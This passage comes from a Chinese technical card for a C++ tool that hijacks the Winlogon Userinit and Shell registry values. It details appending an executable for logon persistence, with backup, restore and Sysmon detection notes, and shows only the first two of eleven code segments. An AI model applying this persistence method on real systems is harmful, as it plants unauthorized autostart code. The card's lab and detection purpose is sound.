# Winlogon Shell 与 Userinit 劫持（R-C2X-236）

语言/运行时：C++17（MSVC x64，管理员令牌；单文件 `Winlogon启动项修改.cpp`） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`advapi32.lib`、`kernel32.lib`、MSVC 19.3x（VS 2022 x64 工具集）、系统 `%SystemRoot%\System32\reg.exe` ｜ 前提与权限：管理员令牌（写 `HKLM`）；仅自备隔离测试虚拟机，操作前打快照并保留外部介质备份；`<HOST_EXE>` 为自备宿主程序，`<BACKUP_REG>` 为整键 `.reg` 备份 ｜ 动作：`reg export "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" <BACKUP_REG>` 备份 → `RegSetValueExW(HKLM, "...\Winlogon", "Userinit"/"Shell", REG_SZ, 保留原完整值并逗号分隔追加 <HOST_EXE>)` → 回读校验 → 操作者注销重登或重启触发 `winlogon.exe → userinit.exe → <HOST_EXE>`；恢复走 `reg import <BACKUP_REG>` 或 `reg add` 复位默认值并复验 ｜ 占位符：`<CONFIG_FILE>`、`<LOG_LEVEL>`、`<HOST_EXE>`、`<BACKUP_REG>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-236 的完整可编译 C++17 单文件操作工具，源文件保存为 `Winlogon启动项修改.cpp`（UTF-8 无 BOM）。它面向防守方与学习者，在**自备隔离测试虚拟机**中说明 Windows 登录流程里 `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon` 下 `Userinit` 与 `Shell` 两个 `REG_SZ` 值如何决定登录时启动的程序链：Winlogon 在认证成功后读取 `Userinit`（默认 `C:\Windows\system32\userinit.exe,`），由 `userinit.exe` 按逗号分隔列表拉起后续程序（默认 `explorer.exe`）；`Shell` 的值同样参与桌面外壳的启动。把自备 `<HOST_EXE>` 以逗号分隔追加到保留原完整值的后面，就能在注销重登或重启后看到 `winlogon.exe → userinit.exe → <HOST_EXE>` 的进程链。工具走完“只读自检 → 备份 → 写值回读 → 操作者注销重登/重启 → 恢复复验”的闭环，把注册表写入与登录进程链放到同一时间线中便于 Sysmon 与安全日志关联。

工具提供三个互斥模式：`--selftest`（默认，只读检查配置、管理员令牌、Winlogon 当前值与备份/宿主文件状态，不写注册表、不启动任何进程）、`--apply`（管理员：核对当前值为默认基线 → `reg export` 备份整键 → `RegSetValueExW` 追加 `<HOST_EXE>` → 回读比较 → 打印下一步注销重登或重启提示，工具自身**不触发注销或重启**）、`--restore`（管理员：有合法备份时 `reg import <BACKUP_REG>`，无备份时用 `reg add` 把 `Userinit` 复位为 `C:\Windows\system32\userinit.exe,`、`Shell` 复位为 `explorer.exe`，然后回读复验）。`--target userinit|shell` 选择本次操作的值，默认 `userinit`。

边界与前提：

- 目标机只能是自备隔离测试虚拟机，操作前打快照，并把 `<BACKUP_REG>` 拷贝一份到**外部介质**；本机日常使用的主机不得执行。`--apply`/`--restore` 写 `HKLM`，需要提升后的管理员令牌。
- `<HOST_EXE>` 只能是自备或公开测试的常规可执行文件（默认示意 `C:\lab\persist\demo-host.exe`），须为存在的绝对路径、扩展名 `.exe`、不在 Windows 系统目录；宿主程序源码不在本卡内，由读者自备，卡片不提交任何二进制样本。
- `<BACKUP_REG>` 是 `reg export` 导出的整个 `Winlogon` 键（UTF-16LE 带 BOM 的 `.reg` 文件），默认 `./backup/winlogon.reg`；已存在时 `--apply` 拒绝覆盖，避免把上次故障前的有效备份冲掉。
- 只写原生 64 位注册表视图，不写 `HKCU\...\Winlogon`（HKCU 同名值是否被具体 Windows 版本读取未核实）、不写 `Notify`/`GinaDLL`（Vista+ 已忽略）、不修改 `AutoAdminLogon` 等凭据相关值、不触碰登录界面或系统 DLL。
- 不做权限提升绕过、不伪造签名、不针对第三方软件投毒、不写真实域名/公网地址/令牌/凭据/密钥；所有路径与日志只使用本地隔离靶场占位值。`--apply` 中途失败不会自动回滚，须按「清理与回滚」执行 `--restore` 或 `reg import <BACKUP_REG>`，必要时恢复快照。
- 配置注入、JSON Lines 日志、退出码与短码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法按 [写作规范](../../../../../项目文档/写作规范.md)。机制与检测依据库内 [Winlogon 与 Active Setup 注释](../../../../../知识库/检测响应/持久化与启动链/Winlogon与ActiveSetup-T1547.004-014.md)、[Windows启动链全景检测映射](../../../../../知识库/检测响应/持久化与启动链/Windows启动链全景/检测映射.md) 第 2.2 节与 [Sysmon 自启动注册表规则](../../../../../知识库/检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/12_13_14_registry_event/include_autoruns_and_startup_keys.xml) 第 15–17 行。

证据状态：**文档核对**。本卡为静态撰写与文档核对，**未编译、未在实机执行、未改写注册表、未采集 Sysmon 或安全日志事件**；登录时 `winlogon.exe` 与 `userinit.exe` 的父子关系、带空格路径的引号处理与 4688 字段随 Windows 构建和审计策略而变，写卡时未实机复验，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **注册表位置、默认值与逗号分隔格式**。目标键为 `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`（`REG_SZ` 值 `Userinit` 与 `Shell`）。Windows 默认 `Userinit` 为 `C:\Windows\system32\userinit.exe,`（末尾带逗号，紧接 `explorer.exe` 由 `userinit.exe` 解析），`Shell` 通常为 `explorer.exe`。Winlogon 按逗号拆分列表并依次启动；本卡**保留读到的原完整值**，只在末尾追加 `,` 与 `<HOST_EXE>`，例如 `C:\Windows\system32\userinit.exe,<HOST_EXE>` 或 `explorer.exe,<HOST_EXE>`。直接覆盖为单个 `<HOST_EXE>` 会替换整个 userinit/shell，属破坏性写法，本卡拒绝。
2. **先备份、先快照，且备份要落在外部介质**。`--apply` 先调用 `%SystemRoot%\System32\reg.exe export "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" <BACKUP_REG> /y` 导出整键并检查文件非空且带 UTF-16LE BOM；已有备份文件则拒绝覆盖（`E_VERIFY`）。值格式错误或 `<HOST_EXE>` 路径带空格未加引号会导致**登录后无法进入桌面**，此时系统内终端可能不可用，必须事先打虚拟机快照并把 `<BACKUP_REG>` 留一份在外部介质，必要时从 WinPE/恢复环境离线挂载 SYSTEM hive 回滚。
3. **路径带空格与非法字符处理**。工具把 `<HOST_EXE>` 经 `GetFullPathNameW` 归整为绝对路径后，若含空格则用双引号包住再追加，避免 `CreateProcess` 把路径截断；同时拒绝 `&`、`<`、`>`、`|`、`^`、`%`、控制字符与未闭合引号等可能改变命令解析语义的字符（`E_ARG`）。工具拒绝裸文件名与 Windows 目录内的宿主，避免把系统程序当宿主写入登录链。
4. **管理员令牌与 `reg import` 的合并语义**。`--apply`/`--restore` 用 `OpenProcessToken` + `TokenElevation` 检查提升状态，非提升直接退出 4（`E_PERM`）；`RegSetValueExW` 返回 `ERROR_ACCESS_DENIED` 同归 4。恢复时 `reg import <BACKUP_REG>` 对已存在的键是**合并而非替换**，不会删除备份之后新增的值；本卡只修改 `Userinit`/`Shell` 两个已存在于导出中的值，故导入会还原它们，但工具仍在导入后回读两个值并与默认基线比对，不一致报 `E_VERIFY`，无备份时则显式 `reg add ... /f` 复位两个默认值。
5. **触发方式与运行上下文**。工具只改注册表，**不执行 `logoff` 或 `shutdown /r`**；由操作者在隔离测试机中主动注销重登或重启。登录时 `winlogon.exe`（SYSTEM）读 `Userinit` 并拉起 `userinit.exe`，`userinit.exe` 在用户登录会话中按列表拉起后续程序，`<HOST_EXE>` 通常在当前登录用户上下文运行；若改的是 `Shell`，则外壳程序与追加宿主的启动链在登录后出现（具体父子关系与 `Shell` 的处理顺序随 Windows 版本而变，写卡时未实机核对）。操作者应在成功进入桌面并采集所需事件后**立即恢复**，不把测试机留在改动状态。
6. **写入后回读与失败分支**。`RegSetValueExW` 之后立即 `RegQueryValueExW` 逐字符比对，不一致按 `E_VERIFY` 退出并提示 `--restore`；若当前 `Userinit`/`Shell` 已经不是默认基线（例如上一次未恢复或系统被其他软件改过），`--apply` 在备份前就拒绝写入，避免覆盖他人配置。`reg.exe` 调用统一走绝对路径 `CREATE_NO_WINDOW`、15 秒超时，超时先终止子进程再按 `E_TIMEOUT` 退出。

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项：`<CONFIG_FILE>`、`<LOG_LEVEL>`、`<HOST_EXE>`（D02 2.4），以及按 D02 命名规则在卡内声明的 `<BACKUP_REG>`（跨卡复用前应先登记到 D02 第 2 节并同步 D18 术语表）。本卡不设 `<REG_PATH>`：注册表基路径固定为 `...\CurrentVersion\Winlogon`，避免误配到任意 `HKLM` 路径。

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<CONFIG_FILE>`（D02 2.4） | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层对象、拒绝重复键与尾随内容；未知字段只记 WARN 键名 |
| `<LOG_LEVEL>`（D02 2.4） | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤阈值，低于该级别不写 |
| `<HOST_EXE>`（D02 2.4） | path，默认 `C:\lab\persist\demo-host.exe`；≤260 字符；自备宿主 PE | `host_exe` | `CSKF_HOST_EXE` | `CSKF_HOST_EXE_DEFAULT` | `--host-exe` | 追加到 `Userinit`/`Shell` 的自备宿主；须为绝对路径、`.exe`、文件存在、不在 Windows 目录；含空格时自动加引号 |
| `<BACKUP_REG>`（本卡新增） | path，默认 `./backup/winlogon.reg`；≤260 字符；父目录不存在时 `--apply` 创建 | `backup_reg` | `CSKF_BACKUP_REG` | `CSKF_BACKUP_REG_DEFAULT` | `--backup-reg` | `reg export` 输出的整键备份；已存在时 `--apply` 拒绝覆盖；恢复时 `reg import`，无备份则复位默认值 |

本卡自有命令行选项（命令行专有，不扩展 D02 占位符表）：`--target userinit|shell`（默认 `userinit`）、`--apply`（备份 + 写值 + 回读，不注销/重启）、`--restore`（导入备份或复位默认值并复验）、`--selftest`（默认，只读检查）、`--help`。合并顺序：命令行 > `CSKF_*` 环境变量（空串视为未设置）> JSON 字段 > 编译期默认宏。错误分类：未知参数、缺值、模式冲突、`--target` 非枚举、`log_level` 非枚举、路径空/超长/格式或宿主目录违规、显式配置不存在退出 1（`E_ARG`）；JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB（`E_JSON`）或已知字段非字符串（`E_VERIFY`）退出 3；注册表当前值非默认基线、已有备份拒绝覆盖、写后回读不一致、恢复后复验不一致、非 x64 构建退出 3（`E_VERIFY`）；非提升管理员令牌、注册表访问被拒、配置文件或备份文件访问被拒退出 4（`E_PERM`）；`reg.exe` 执行失败/超时、备份写入或普通系统错误、未预期异常退出 2（`E_INTERNAL` 或 `E_TIMEOUT`）。

隔离靶场 `cskf.json` 示例（仅本卡字段，合法 JSON，可用 `jq -e . cskf.json` 校验；不含真实令牌、凭据与主机信息）：

```json
{
  "host_exe": "C:\\lab\\persist\\demo-host.exe",
  "backup_reg": "./backup/winlogon.reg",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场临时目录使用，测试后删除，不提交入库；`host_exe` 须为实际存在的自备绝对路径（JSON 中反斜杠写作 `\\`）；默认配置不存在时跳过 JSON 层并记 `config.default_missing` WARN。
检测/噪声：读取配置只产生对配置文件的读访问（可能留下文件审计记录），不改注册表、不启动进程；`config.loaded` 只记路径字符串与级别，不打印配置原文。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增固定字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `winlogonpersist`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选 `err`、`bytes`（备份文件字节数）。事件名：`config.load`、`config.unknown_field`、`config.default_missing`、`config.loaded`、`selftest.begin`、`selftest.ok`、`admin.check`、`registry.state`、`apply.begin`、`backup.begin`、`backup.ok`、`backup.exists`、`backup.verified`、`reg.write.ok`、`reg.verify.ok`、`apply.ok`、`restore.begin`、`restore.import.ok`、`restore.no_backup`、`restore.default.ok`、`restore.verify.ok`、`reg.exec`、`fatal`。这些是**操作工具自产日志**，不是系统遥测，也不等同于 Sysmon 事件。

一条虚构的成功流程日志示例（时间戳为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.100Z","level":"INFO","component":"winlogonpersist","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: host=C:\\lab\\persist\\demo-host.exe backup=./backup/winlogon.reg log_level=INFO json_loaded=true"}
{"ts":"2026-12-23T08:00:00.120Z","level":"INFO","component":"winlogonpersist","event":"backup.verified","session_id":"","task_id":"","rc":0,"msg":"reg export backup verified: UTF-16LE BOM present","bytes":2048}
{"ts":"2026-12-23T08:00:00.150Z","level":"INFO","component":"winlogonpersist","event":"reg.verify.ok","session_id":"","task_id":"","rc":0,"msg":"Userinit readback matches appended value"}
{"ts":"2026-12-23T08:00:00.160Z","level":"INFO","component":"winlogonpersist","event":"apply.ok","session_id":"","task_id":"","rc":0,"msg":"apply completed; logoff or reboot required to trigger; restore after observation"}
{"ts":"2026-12-23T08:00:40.000Z","level":"INFO","component":"winlogonpersist","event":"restore.import.ok","session_id":"","task_id":"","rc":0,"msg":"backup imported via reg import"}
{"ts":"2026-12-23T08:00:40.080Z","level":"INFO","component":"winlogonpersist","event":"restore.verify.ok","session_id":"","task_id":"","rc":0,"msg":"Userinit and Shell match default baseline"}
```
条件：仅在已授权隔离靶场运行；`stderr` 重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 只含阶段、值名、状态 0/1 与备份字节数，不写凭据、令牌或内存地址；真实检测以 Sysmon 13/12/1/7、安全日志 4688 与登录/重启时间线为准。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 只读检查通过；`--apply` 备份、写值、回读全部成功；`--restore` 导入/复位并复验通过 |
| 1 | `E_ARG` | 未知参数或缺值；模式冲突；`--target` 非 `userinit`/`shell`；`log_level` 非枚举；路径空或超 260 字符；`host_exe` 非 `.exe`、非绝对路径、文件不存在或位于 Windows 目录；`backup_reg` 非 `.reg`；显式 `--config`/`CSKF_CONFIG` 不存在或指向目录 |
| 2 | `E_INTERNAL` / `E_TIMEOUT` | 配置读取非常见 I/O 失败；`reg.exe` 找不到或启动失败；`reg export`/`reg import`/`reg add` 返回非 0；`reg.exe` 等待超时（`E_TIMEOUT`）；备份文件写入失败；注册表 API 非权限类失败；`main` 未预期异常 |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB 或尾随内容（`E_JSON`）；已知 JSON 字段非字符串、目标当前值非默认基线、已有备份拒绝覆盖、`reg export` 后备份缺失或为空/无 BOM、写后回读不一致、恢复后复验不一致、非 x64 构建（`E_VERIFY`） |
| 4 | `E_PERM` | 非提升管理员令牌执行 `--apply`/`--restore`；`RegOpenKeyExW`/`RegSetValueExW`/`RegQueryValueExW` 返回 `ERROR_ACCESS_DENIED`；配置文件或备份文件访问被拒 |

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS Winlogon启动项修改.cpp advapi32.lib kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `Winlogon启动项修改.exe`，编译产物不提交）。

校验：`Winlogon启动项修改.exe --selftest --host-exe C:\lab\persist\demo-host.exe --backup-reg .\backup\winlogon.reg`（只读检查，期望 `stdout` 输出 `selftest ok: target=userinit admin=... userinit_default=... shell_default=... host_exists=1 backup_exists=... writes=0` 且退出 0；`stderr` 为 D02 JSON Lines，可用 `2>verify.jsonl` 后 `jq -c . verify.jsonl` 校验；本卡未编译、未运行，上述为预期结果而非实测输出）。

## 代码单元

源码按职责分为 11 段，下方每段依次给出解析、代码块与紧邻的 `条件：`、`检测/噪声：` 两行；同一文件 `Winlogon启动项修改.cpp` 的各段按源码顺序拼合（去掉各块首行 `// Winlogon启动项修改.cpp 第 n/11 段` 注释）即得可由 `构建：`/`校验：` 处理的单文件程序。注释按 [写作规范](../../../../../项目文档/写作规范.md)「详尽注释」与 D02 第 7.1 节补写，写意图、约束与失败走向。

### 1. 文件头、常量、受控错误与全局状态

本段给出 `Winlogon启动项修改.cpp` 的用途说明、编译宏与头文件集合、Winlogon 键与默认值常量、模式/目标枚举、`CardError` 错误类型以及命令行、配置与日志级别的全局状态。`CardError` 把 D02 退出码与短码携带到 `main` 统一记 `fatal`；源文件只实现操作工具，不包含宿主程序。

```cpp
// Winlogon启动项修改.cpp 第 1/11 段：文件头、常量、受控错误与全局状态
// Winlogon Shell 与 Userinit 劫持 —— R-C2X-236 源文件头；仅自备隔离测试机管理员令牌运行。
// 用途：先 reg export 备份整键，再用 RegSetValueExW 在 Userinit/Shell 原完整值后
//       逗号分隔追加自备宿主路径；触发由操作者注销重登/重启完成，工具不主动重启。
// 输入：--config/CSKF_CONFIG（D02 四层配置）、--host-exe、--backup-reg、--log-level、
//       --target userinit|shell、--apply、--restore、--selftest、--help。
// 依赖：Windows SDK 10.0.22621、advapi32.lib、kernel32.lib、
//       MSVC 19.3x x64、系统 reg.exe；不依赖第三方库与自定义头文件。
// 输出：stderr 上 JSON Lines 日志（D02 第 4 节），stdout 上 selftest/help 摘要；
//       退出码 0–4 按 D02 第 5.1 节。不写真实凭据、公网地址与第三方宿主。
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // Windows 10：TokenElevation 等结构与 API 可用
#endif
#include <windows.h>
#include <winreg.h>
#include <algorithm>
#include <cctype>
#include <chrono>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <exception>
#include <iterator>          // std::begin/std::end：用于已知字段数组线性查找
#include <string>
#include <utility>
#include <vector>
// 匿名命名空间内所有符号仅本翻译单元可见；常量集中在此，便于核对注册表路径与默认值。
namespace {
// kWinlogonKey 为 RegOpenKeyExW 使用的相对子键；kWinlogonFull 为 reg.exe 使用的完整路径。
constexpr const wchar_t* kWinlogonKey =
    L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon";
constexpr const wchar_t* kWinlogonFull =
    L"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon";
// 默认基线值：Userinit 末尾保留系统自带逗号，Shell 默认为 explorer.exe。
constexpr const wchar_t* kDefaultUserinit = L"C:\\Windows\\system32\\userinit.exe,";
constexpr const wchar_t* kDefaultShell = L"explorer.exe";
constexpr const wchar_t* kValueUserinit = L"Userinit";
constexpr const wchar_t* kValueShell = L"Shell";
// kMaxPath 与 kMaxCfgBytes 对应 D02 路径 ≤260 字符、配置 ≤1 MiB 的上限。
constexpr DWORD kMaxPath = 260;
constexpr DWORD kMaxCfgBytes = 1048576;
constexpr DWORD kMaxValueChars = 1024;   // 防止拼出超长 REG_SZ 值破坏登录流程
constexpr DWORD kRegWaitMs = 15000;      // reg.exe 单次调用等待上限
// 日志级别数值与 D02 第 4.1 节枚举顺序一致：DEBUG/INFO/WARN/ERROR。
constexpr int kLevelDebug = 0, kLevelInfo = 1, kLevelWarn = 2, kLevelError = 3;
// Mode：工具三个互斥模式；默认只读自检，避免误执行写注册表分支。
enum class Mode { Selftest, Apply, Restore };
// TargetValue：本次面向的 Winlogon 值，默认 Userinit；Shell 为清单行给出的备选位置。
enum class TargetValue { Userinit, Shell };
// Options：四层配置合并后的最终取值，以及模式、目标与配置入口标记。
struct Options {
    Mode mode = Mode::Selftest;
    TargetValue target = TargetValue::Userinit;
    std::wstring hostExe;
    std::wstring backupReg;
    std::wstring logLevel = L"INFO";
    bool configExplicit = false;
    bool help = false;
};
// CliOverride：命令行层取值与出现标记，供 loadConfig 按“命令行 > 环境 > JSON > 宏”覆盖。
struct CliOverride {
    bool hostExe = false, backupReg = false, logLevel = false;
    std::wstring hostExeVal, backupRegVal, logLevelVal;
};
// CardError：受控异常；code 为 D02 第 5.1 节退出码（0–4），shortCode 为第 5.2 节短码。
struct CardError : std::exception {
    int code;
    const char* shortCode;
    std::string detail;
    CardError(int c, const char* sc, const std::string& d)
        : code(c), shortCode(sc), detail(d) {}
};
// 全局日志阈值与合并后配置；emitLog 在配置加载前使用默认 INFO 级别。
int g_logLevel = kLevelInfo;
Options g_opt;
}  // namespace
```
条件：见卡头前提；本段另需以 MSVC 19.3x x64、Windows SDK 10.0.22621 编译；所有常量为本地隔离靶场默认值，不含真实资产。
检测/噪声：无独立行为，随主流程（配置合并、备份、写值与恢复）触发；本段只有编译期声明与静态存储，不产生注册表、进程或文件事件。

### 2. 日志输出与 Win32 通用辅助

本段实现 UTF-8/UTF-16 转换、RFC 3339 UTC 毫秒时间戳、D02 JSON Lines 日志输出、管理员令牌提升检查、系统 `reg.exe` 路径定位以及文件与路径基础操作。日志固定字段每行必出，可选 `err`/`bytes` 仅在不适用时省略，不写 `null` 占位。

```cpp
// Winlogon启动项修改.cpp 第 2/11 段：日志输出与 Win32 通用辅助
// 本段函数：宽字符与 UTF-8 转换、时间戳、JSON 转义、日志、令牌与路径辅助。
// 输入：D02 日志级别与短文本消息；输出：stderr 单行 JSON 对象或布尔/路径结果。
// 失败分支：转换或时间格式化失败回退为可读替代文本；令牌查询失败按 E_PERM 抛出。
// utf8FromWide / wideFromUtf8：在 Win32 wchar_t 与 D02 要求的 UTF-8 之间转换。
std::string utf8FromWide(const std::wstring& w) {
    if (w.empty()) return "";
    int n = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), -1, nullptr, 0, nullptr, nullptr);
    if (n <= 0) return "";
    std::string s(static_cast<size_t>(n - 1), '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.c_str(), -1, &s[0], n, nullptr, nullptr);
    return s;
}
std::wstring wideFromUtf8(const std::string& s) {
    if (s.empty()) return L"";
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), -1, nullptr, 0);
    if (n <= 0) throw CardError(3, "E_VERIFY", "config value is not valid UTF-8");
    std::wstring w(static_cast<size_t>(n - 1), L'\0');
    MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), -1, &w[0], n);
    return w;
}
// jsonEscape：把 msg/err 转义为合法 JSON 字符串内容，控制字符以 \u00XX 表示。
std::string jsonEscape(const std::string& s) {
    static const char* kHex = "0123456789abcdef";
    std::string out;
    out.reserve(s.size() + 8);
    for (unsigned char c : s) {
        // 引号与反斜杠必须转义；其余控制字符统一以小写十六进制转义，保证单行输出。
        if (c == '"' || c == '\\') { out.push_back('\\'); out.push_back(static_cast<char>(c)); }
        else if (c < 0x20) {
            out += "\\u00"; out.push_back(kHex[c >> 4]); out.push_back(kHex[c & 0xF]);
        } else out.push_back(static_cast<char>(c));
    }
    return out;
}
// rfc3339UtcNow：按 D02 第 4.1 节生成带 Z 的 UTC 毫秒时间戳。
std::string rfc3339UtcNow() {
    auto now = std::chrono::system_clock::now();
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(now.time_since_epoch()) % 1000;
    std::time_t t = std::chrono::system_clock::to_time_t(now);
    std::tm utc{};
    gmtime_s(&utc, &t);  // MSVC 安全版本；始终输出 UTC，不使用本地时区。
    char buf[32] = {};
    std::strftime(buf, sizeof(buf), "%Y-%m-%dT%H:%M:%S", &utc);
    char tail[8] = {};
    std::snprintf(tail, sizeof(tail), ".%03lldZ", static_cast<long long>(ms.count()));
    return std::string(buf) + tail;
}
// levelName：把数值级别映射为 D02 枚举字符串，越界时回退 INFO。
const char* levelName(int level) {
    if (level == kLevelDebug) return "DEBUG";
    if (level == kLevelWarn) return "WARN";
    if (level == kLevelError) return "ERROR";
    return "INFO";
}
// emitLog：按 g_logLevel 过滤并向 stderr 写一行 D02 JSON Lines；msg 限制单行与长度。
// 可选 err 与 bytes 仅在非空/非负时输出，不写 null 占位；不打印配置原文或凭据。
void emitLog(int level, const char* event, int rc, const std::string& msg,
             const std::string& err = "", long long bytes = -1) {
    if (level < g_logLevel) return;  // 低于阈值的日志不写，减少靶场日志量。
    std::string clean = msg;
    // 换行与回车会破坏 JSON Lines 的一行一件约束，统一替换为空格并截断超长文本。
    for (char& c : clean) if (c == '\n' || c == '\r') c = ' ';
    if (clean.size() > 256) clean.resize(256);
    std::string line = "{\"ts\":\"" + rfc3339UtcNow() + "\",\"level\":\"" +
        std::string(levelName(level)) + "\",\"component\":\"winlogonpersist\",\"event\":\"" +
        jsonEscape(event) + "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" +
        std::to_string(rc) + ",\"msg\":\"" + jsonEscape(clean) + "\"";
    if (!err.empty()) line += ",\"err\":\"" + jsonEscape(err) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    line += "}\n";
    std::fwrite(line.c_str(), 1, line.size(), stderr);
    std::fflush(stderr);  // 写注册表前后立即落盘，便于崩溃时定位最后一步。
}
// isElevated：读取当前进程令牌的 TokenElevation，判断是否为提升后的管理员令牌。
bool isElevated() {
    HANDLE hToken = nullptr;
    // TOKEN_QUERY 仅查询自身令牌属性，不请求写权限，不会触发额外提权提示。
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) return false;
    TOKEN_ELEVATION elev{};
    DWORD cb = sizeof(elev);
    BOOL ok = GetTokenInformation(hToken, TokenElevation, &elev, sizeof(elev), &cb);
    CloseHandle(hToken);
    return ok && elev.TokenIsElevated != 0;
}
// getSystemRegExe：拼出 %SystemRoot%\System32\reg.exe 绝对路径，不从 PATH 搜索。
std::wstring getSystemRegExe() {
    wchar_t dir[MAX_PATH] = {};
    UINT n = GetSystemDirectoryW(dir, MAX_PATH);
    if (n == 0 || n >= MAX_PATH) throw CardError(2, "E_INTERNAL", "GetSystemDirectoryW failed");
    return std::wstring(dir) + L"\\reg.exe";
}
// pathExists / regularFileExists：用 GetFileAttributesW 判定路径存在与普通文件属性。
bool pathExists(const std::wstring& p) {
    DWORD a = GetFileAttributesW(p.c_str());
    return a != INVALID_FILE_ATTRIBUTES;
}
bool regularFileExists(const std::wstring& p) {
    DWORD a = GetFileAttributesW(p.c_str());
    return a != INVALID_FILE_ATTRIBUTES && (a & FILE_ATTRIBUTE_DIRECTORY) == 0;
}
// fullPathWide：把相对或带目录路径归整为绝对路径；失败返回 false 由调用方报错。
bool fullPathWide(const std::wstring& in, std::wstring& out) {
    if (in.empty() || in.size() > kMaxPath) return false;
    std::vector<wchar_t> buf(kMaxPath + 1, L'\0');
    DWORD n = GetFullPathNameW(in.c_str(), static_cast<DWORD>(buf.size()), buf.data(), nullptr);
    if (n == 0 || n > kMaxPath) return false;
    out.assign(buf.data(), n);
    return true;
}
// lowerWide / endsWithWide：仅处理 ASCII 大小写，用于扩展名与系统目录前缀比较。
std::wstring lowerWide(const std::wstring& s) {
    std::wstring r = s;
    for (wchar_t& c : r) if (c >= L'A' && c <= L'Z') c = static_cast<wchar_t>(c - L'A' + L'a');
    return r;
}
bool endsWithWide(const std::wstring& s, const std::wstring& suffix) {
    return s.size() >= suffix.size() &&
           lowerWide(s.substr(s.size() - suffix.size())) == lowerWide(suffix);
}
// baseNameWide：取最后一个反斜杠或斜杠之后的文件名，用于日志中脱敏显示路径。
std::wstring baseNameWide(const std::wstring& p) {
    size_t pos = p.find_last_of(L"\\/");
    return pos == std::wstring::npos ? p : p.substr(pos + 1);
}
// ensureParentDir：逐级创建备份文件所在父目录，避免 reg export 因目录不存在失败。
bool ensureParentDir(const std::wstring& path) {
    size_t pos = path.find_last_of(L"\\/");
    if (pos == std::wstring::npos) return true;
    std::wstring dir = path.substr(0, pos);
    if (dir.empty() || dir.size() == 2 && dir[1] == L':') return true;
    for (size_t i = 3; i <= dir.size(); ++i) {
        // 从盘符之后逐段 CreateDirectoryW；已存在时忽略 ERROR_ALREADY_EXISTS。
        if (i == dir.size() || dir[i] == L'\\' || dir[i] == L'/') {
            std::wstring part = dir.substr(0, i);
            if (!CreateDirectoryW(part.c_str(), nullptr) && GetLastError() != ERROR_ALREADY_EXISTS)
                return false;
        }
    }
    return true;
}
```
条件：见卡头前提；本段另需 `stderr` 可由调用方重定向到仅当前用户可读写的受控文件；`isElevated` 只检查当前进程令牌提升状态，不代表 `HKLM` 写 ACL 一定允许。
检测/噪声：无独立注册表写入行为；`emitLog` 在 `stderr` 产生 D02 JSON Lines，`GetTokenInformation` 与文件属性查询通常不产生 Sysmon 事件；真实写入检测仍以 Sysmon 13/12 与 4688 为准。

### 3. 配置结构与严格 JSON 解析

本段解析可选的 UTF-8 JSON 配置文件：拒绝 BOM、非 UTF-8、重复键、顶层非对象与尾随内容，未知字段记 `WARN` 键名，已知字段保留字符串值供合并；非字符串值按类型不符处理。解析器只处理本卡需要的扁平字符串对象，避免引入第三方 JSON 库。

```cpp
// Winlogon启动项修改.cpp 第 3/11 段：配置结构与严格 JSON 解析
